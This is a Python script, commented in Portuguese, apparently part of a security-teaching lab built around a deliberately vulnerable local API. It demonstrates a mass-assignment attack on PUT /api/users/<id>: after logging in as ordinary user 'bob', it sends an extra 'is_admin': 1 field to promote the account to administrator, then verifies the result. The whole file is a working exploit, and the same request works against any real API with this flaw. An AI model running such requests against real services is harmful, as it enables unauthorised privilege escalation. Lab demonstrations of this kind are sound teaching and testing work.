"""
Ataque 3: Mass Assignment -> escalonamento de privilégio
-----------------------------------------------------------
Demonstra que o endpoint PUT /api/users/<id> aceita qualquer campo enviado
no corpo da requisição, inclusive "is_admin". Um usuário comum ('bob') pode
assim se autopromover a administrador.

Uso:
    python attacks/03_mass_assignment_privesc.py
"""
import requests

BASE_URL = "http://localhost:5000"


def login(username, password):
    r = requests.post(f"{BASE_URL}/api/login",
                       json={"username": username, "password": password})
    r.raise_for_status()
    return r.json()["token"]


def main():
    print("[*] Autenticando como 'bob' (usuário comum, is_admin=0)...")
    token = login("bob", "123456")
    headers = {"Authorization": f"Bearer {token}"}

    # bob tem id=2 no banco de seed (ver vulnerable_api/init_db.py)
    bob_id = 2

    print("[*] Estado atual de bob:")
    r = requests.get(f"{BASE_URL}/api/users/{bob_id}", headers=headers)
    print("    ", r.json())

    print("\n[*] Enviando PUT com campo extra 'is_admin': 1 (não deveria ser aceito)...")
    r = requests.put(
        f"{BASE_URL}/api/users/{bob_id}",
        headers=headers,
        json={"email": "bob-novo@example.test", "is_admin": 1},
    )
    print("    resposta:", r.status_code, r.json())

    print("\n[*] Conferindo estado de bob após o ataque:")
    r = requests.get(f"{BASE_URL}/api/users/{bob_id}", headers=headers)
    data = r.json()
    print("    ", data)

    if data.get("is_admin") == 1:
        print("\n[!] ESCALONAMENTO DE PRIVILÉGIO BEM-SUCEDIDO: 'bob' agora é admin.")
    else:
        print("\n[*] O servidor bloqueou o campo is_admin (comportamento esperado na versão segura).")


if __name__ == "__main__":
    main()
